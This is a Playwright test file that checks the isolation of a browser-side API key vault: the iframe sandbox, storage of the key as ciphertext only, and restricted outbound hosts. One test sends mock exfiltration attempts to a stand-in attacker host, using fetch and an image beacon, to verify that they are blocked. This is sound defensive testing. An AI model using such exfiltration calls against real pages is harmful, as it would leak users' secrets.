import { expect, test, type Page } from '@playwright/test';

const SECRET = 'sk-e2e-SECRET-0123456789';
const PASSPHRASE = 'frase longa do cofre';

async function openVault(page: Page) {
  await page.addInitScript(() => window.localStorage.setItem('sdq-intro-seen', '1'));
  await page.goto('/play');
  await page.getByTestId('library-sandbox-cta').click();
  await page.getByTestId('canvas-tab-mentor').click();
  await page.getByText('Usar a minha IA').click();
  return page.frameLocator('[data-testid="mentor-vault-frame"]');
}

async function mockOpenAi(page: Page) {
  const seen: { authorization?: string; origin?: string; body?: string }[] = [];
  await page.context().route('https://api.openai.com/**', async (route) => {
    const request = route.request();
    const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };
    if (request.method() === 'OPTIONS') {
      await route.fulfill({ status: 204, headers: cors });
      return;
    }
    const headers = await request.allHeaders();
    seen.push({ authorization: headers.authorization, origin: headers.origin, body: request.postData() ?? '' });
    await route.fulfill({
      status: 200,
      headers: { ...cors, 'content-type': 'application/json' },
      body: JSON.stringify({ choices: [{ message: { content: '{"title":"Da sua IA","body":"Comece pelo banco."}' } }] }),
    });
  });
  return seen;
}

test.describe('API key vault', () => {
  test('the game page can use the key but can never read it', async ({ page }) => {
    const seen = await mockOpenAi(page);
    const vault = await openVault(page);

    await vault.locator('select').selectOption('openai');
    await vault.getByLabel('Modelo').fill('model-x');
    await vault.getByLabel('Chave da API').fill(SECRET);
    await vault.getByRole('button', { name: 'Usar esta chave' }).click();
    await expect(page.getByTestId('mentor-own-status')).toHaveAttribute('data-active', 'true');

    const leak = await page.evaluate((secret) => {
      const frame = document.querySelector<HTMLIFrameElement>('[data-testid="mentor-vault-frame"]')!;
      let dom = 'blocked';
      try {
        dom = frame.contentDocument ? 'readable' : 'blocked';
      } catch {
        dom = 'blocked';
      }
      let win = 'blocked';
      try {
        win = (frame.contentWindow as unknown as { document: Document }).document ? 'readable' : 'blocked';
      } catch {
        win = 'blocked';
      }
      const stores = JSON.stringify({ ...localStorage }) + JSON.stringify({ ...sessionStorage }) + document.cookie;
      return { dom, win, inStorage: stores.includes(secret), inPage: document.documentElement.outerHTML.includes(secret), sandbox: frame.getAttribute('sandbox') };
    }, SECRET);
    expect(leak).toEqual({ dom: 'blocked', win: 'blocked', inStorage: false, inPage: false, sandbox: 'allow-scripts' });

    await page.getByTestId('mentor-question').fill('Por onde eu começo?');
    await page.getByTestId('mentor-ask').click();
    await expect(page.getByTestId('mentor-result-title')).toHaveText('Da sua IA');
    expect(seen).toHaveLength(1);
    expect(seen[0]!.authorization).toBe(`Bearer ${SECRET}`);
    expect(seen[0]!.origin).toBe('null');
    expect(seen[0]!.body).toContain('Por onde eu começo?');
  });

  test('the vault cannot send anything to a host outside the provider list', async ({ page }) => {
    await openVault(page);
    const frame = page.frames().find((f) => f.url().includes('vault.html'))!;
    const outcome = await frame.evaluate(async () => {
      try {
        await fetch('https://attacker.example/steal?k=1', { mode: 'no-cors' });
        return 'sent';
      } catch {
        return 'blocked';
      }
    });
    expect(outcome).toBe('blocked');
    const beacon = await frame.evaluate(() => {
      const img = new Image();
      return new Promise<string>((resolve) => {
        img.onload = () => resolve('sent');
        img.onerror = () => resolve('blocked');
        img.src = 'https://attacker.example/pixel.gif?k=1';
      });
    });
    expect(beacon).toBe('blocked');
  });

  test('remembering stores only ciphertext and needs the passphrase to come back', async ({ page }) => {
    await mockOpenAi(page);
    let vault = await openVault(page);

    await vault.locator('select').selectOption('openai');
    await vault.getByLabel('Modelo').fill('model-x');
    await vault.getByLabel('Chave da API').fill(SECRET);
    await vault.getByLabel('Lembrar neste navegador').check();
    await vault.getByLabel('Senha do cofre (mínimo').fill(PASSPHRASE);
    await vault.getByRole('button', { name: 'Usar esta chave' }).click();
    await expect(page.getByTestId('mentor-own-status')).toHaveAttribute('data-active', 'true');

    const stored = await page.evaluate(() => localStorage.getItem('sdq-vault-sealed'));
    expect(stored).toBeTruthy();
    expect(stored).not.toContain(SECRET);
    expect(stored).not.toContain(PASSPHRASE);
    expect(JSON.parse(stored!)).toMatchObject({ v: 1, iter: 600000 });

    vault = await openVault(page);
    await expect(page.getByTestId('mentor-own-status')).toHaveAttribute('data-active', 'false');
    await vault.getByLabel('Senha do cofre', { exact: true }).fill('senha errada mesmo');
    await vault.getByRole('button', { name: 'Destravar' }).click();
    await expect(vault.locator('.status')).toHaveText('Senha do cofre incorreta.');
    await vault.getByLabel('Senha do cofre', { exact: true }).fill(PASSPHRASE);
    await vault.getByRole('button', { name: 'Destravar' }).click();
    await expect(page.getByTestId('mentor-own-status')).toHaveAttribute('data-active', 'true');
  });
});
